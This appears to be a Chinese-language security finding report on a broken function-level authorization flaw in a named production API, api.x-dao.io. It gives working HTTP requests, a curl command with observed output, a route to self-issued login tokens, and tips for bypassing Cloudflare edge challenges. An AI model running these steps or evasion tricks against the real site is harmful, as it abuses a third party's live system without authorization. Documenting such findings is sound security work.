# x-dao.io POST /api/protocol-market-stats/rebuild —— 功能级授权缺失（BFLA）

## 一句话
产品 API 规范把它写成「运维手动刷新」接口，实现却只校验「是否登录」，于是任何注册用户（哪怕零行为新钱包）都能触发全库统计重建。

## 定性依据
- 接口语义（api.md:1115-1122，产品自有文档）：
  「全量重建协议统计 Redis 缓存……从 DB 全量覆盖写入 Redis……用于口径变更或缓存异常后的手动刷新；无需 body」
  → 这是**运维/维护类写操作**，天然应当要求管理员角色或 IP 白名单。
- 实现行为：只做通配 Bearer 校验，无角色、无白名单、无管理员地址集合比对。
- 结论：鉴权存在（authn）、授权为空（authz）→ BFLA / 功能级授权缺失。

## 影响面（如实，不吹）
1. DB 侧：反复触发会对 user_performance_daily / pool_liquidity_daily 做全表扫描聚合；量大时可被当作低成本资源消耗点。
2. 缓存侧：任意时刻用 DB 快照覆盖 Redis，缓存口径会在非运维窗口被改写（与运营/对账时点的数据一致性冲突）。
3. 信息面：响应直接回显内部缓存规模（series_count / aggregate_count），可被当作内部统计量 oracle。
4. 不能直接改余额、不能提现 —— 与「见血」级目标无关，不要误报。

## 前置条件
- api.x-dao.io 可达（前端 www.x-dao.io 只是壳，必须打 api 子域）。
- 一个可签名钱包（eth_account 即可）+ 前端同格式 SIWE message 走 POST /api/auth/login 换 JWT。
  该接口本身还有 nonce/时间窗缺失问题（见同库 x-dao-siwe-login-no-nonce-no-expiry-no-domain-replay-jwt），所以新钱包可零成本自助登录。
- curl 需带 --noproxy '*'（本地代理会改写源 IP / 回包，易把边缘拦截误判成「接口不存在」）。
  若被 CF/ESA 挑战：用 --resolve 把 api 域名绑到边缘 IP 直连，或换浏览器 TLS 指纹。

## 复现（三步，缺一不可）

### 步骤 0：拿一个普通用户 JWT（新钱包，零行为）
```bash
# 1) 生成钱包 + 自签 EIP-191 message（message 由前端模板拼装，客户端自构造即可）
# 2) POST /api/auth/login，body 形如 {"address":"0x...","message":"...","signature":"0x..."}
# 3) 取回 JWT（HS256），不要求该地址有任何链上行为/入金/持仓
```

### 步骤 1：无 token —— 证明路由要求登录
```http
POST /api/protocol-market-stats/rebuild HTTP/2
Host: api.x-dao.io
Content-Type: application/json

{}
```
```json
HTTP/2 401
{"code":401,"error":"UNAUTHORIZED","message":"Unauthorized"}
```

### 步骤 2：垃圾 token —— 证明 token 被真实验签（而非只判头存在）
```http
POST /api/protocol-market-stats/rebuild HTTP/2
Host: api.x-dao.io
Authorization: Bearer garbage.token.value
Content-Type: application/json

{}
```
```json
HTTP/2 500
{"code":500,"error":"TOKEN_VERIFICATION_FAILED","message":"invalid token"}
```
> 若此步直接返回 200，问题性质升级为「完全不验签」，另立条目。

### 步骤 3：普通用户 JWT —— 核心验证
```bash
curl -sS --noproxy '*' -X POST 'https://api.x-dao.io/api/protocol-market-stats/rebuild' \
  -H 'Authorization: Bearer <零行为新钱包的 JWT>' \
  -H 'Content-Type: application/json' \
  -d '{}'
```
实测回显：
```json
HTTP/2 200
{"code":0,"data":{"series_count":69,"aggregate_count":69}}
```

## 判据
- 步骤 3 返回 200 + code:0，且 data 里是**真实的重建计数**（与平台统计规模量级对得上）→ BFLA 成立：
  一个未被授予管理角色的普通账号，成功执行了只该由运维触发的全局写操作。
- 反面对照：若返回 403 / "FORBIDDEN" / "ADMIN_REQUIRED"，说明存在角色门控，本条不成立。

## 失败常见原因
| 现象 | 原因 |
|---|---|
| 401 / 403 且带边缘头（cf-ray / server: cloudflare） | 被 CF/ESA 策略拦在前置层，不是应用返回，需 --resolve 直连边缘或换指纹 |
| 500 TOKEN_VERIFICATION_FAILED | JWT 过期/签名不匹配/secret 轮换过，重新登录换新 token |
| 404 | 打到了 www.x-dao.io 或路径前缀写错（必须 api 子域 + /api/ 前缀） |
| 200 但 data 为空 | 可能命中了缓存分支或参数被忽略，确认 body 与文档一致（无需 body），再复查 code 字段 |
| 本地代理下全部超时/回显异常 | 忘了 --noproxy '*'，或 requests 没设 trust_env=False |

## 生产副作用与红线
- 这是**真实写操作**：会全表扫描并覆盖 Redis 统计缓存。验证一次即止，禁止循环、并发、压测式调用。
- 不要为了看"更多计数"反复刷新；一次 200 已足以定性。
- 该接口的 200 回显里只有规模计数，不含业务明细，别把它当数据导出面。

## 关联条目（同一目标，勿合并）
- `x-dao-siwe-login-no-nonce-no-expiry-no-domain-replay-jwt`：本次拿 JWT 的前置（登录不校验 nonce/时间窗）。
- `x-dao-sys-config-key-unauth-config-read`：同目标另一处路由级完全未鉴权的读接口。
本条独立点是「**已登录但缺角色门控的写操作**」，与前两条根因不同。